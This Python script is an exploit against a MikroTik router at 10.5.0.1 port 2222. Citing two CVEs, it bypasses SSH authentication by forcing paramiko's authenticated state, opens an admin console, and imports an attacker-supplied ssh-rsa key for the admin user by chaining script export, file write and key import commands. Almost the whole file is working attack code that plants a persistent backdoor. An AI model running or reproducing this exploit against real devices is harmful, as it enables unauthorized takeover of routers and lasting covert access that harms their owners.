#!/usr/bin/env python3
"""Insert an ssh-rsa public key for the admin user on MikroTik 10.5.0.1:2222.

Uses the proven unauthenticated full-admin console (CVE-2026-67279 + CVE-2026-86060):
  /system script export file=<name>       -> creates <name>.rsc (only working file-create primitive)
  /file set <name>.rsc contents="<pub>"   -> raw text write
  /user ssh-keys import public-key-file=<name>.rsc user=admin

Usage: insert_rsa_key.py "<ssh-rsa AAAA... comment>"
"""
import re
import socket
import sys
import time

import paramiko

HOST, PORT = "10.5.0.1", 2222
identity, mask, veof = b"0", b"4294967295", b"\x04"
NAME = "cairn-rsa"


def admin_console():
    s = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None
    t.start_client(timeout=10)
    try:
        t.auth_password("-2", "x")
    except Exception as e:
        print("[1] auth_password('-2') ->", type(e).__name__)
    t.renegotiate_keys()
    try:
        t.is_authenticated = lambda: True
    except Exception:
        pass
    chan = t.open_session(timeout=10)
    chan.get_pty(term="vt100", width=1000, height=50)  # wide PTY: the long key must not wrap
    chan.invoke_shell()
    time.sleep(0.6)
    chan.send(identity + b"\x00" + mask + b"\x00" + veof + veof)
    buf = b""
    end = time.time() + 12
    while time.time() < end:
        if chan.recv_ready():
            buf += chan.recv(65536)
            if b"\x1b[6n" in buf:
                chan.send(b"\x1b[24;80R")
                buf = buf.replace(b"\x1b[6n", b"", 1)
            if b"] >" in buf:
                break
        time.sleep(0.02)
    print("[2] prompt:", b"] >" in buf)
    return t, chan


def run(chan, cmd, settle=1.5, tmo=25):
    chan.send(cmd.encode() + b"\r")
    b = b""
    end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b:
                break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready():
        b += chan.recv(65536)
    x = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", b.decode(errors="replace"))
    print("\n$ %s\n%s" % (cmd, x))
    return x


if __name__ == "__main__":
    pub = sys.argv[1].strip()
    assert pub.startswith("ssh-rsa ") and '"' not in pub
    t, chan = admin_console()
    run(chan, "/user ssh-keys print detail")
    run(chan, "/system script export file=%s" % NAME)
    run(chan, '/file set %s.rsc contents="%s"' % (NAME, pub))
    run(chan, '/file print detail where name="%s.rsc"' % NAME)
    run(chan, "/user ssh-keys import public-key-file=%s.rsc user=admin" % NAME)
    run(chan, "/user ssh-keys print detail")
    t.close()
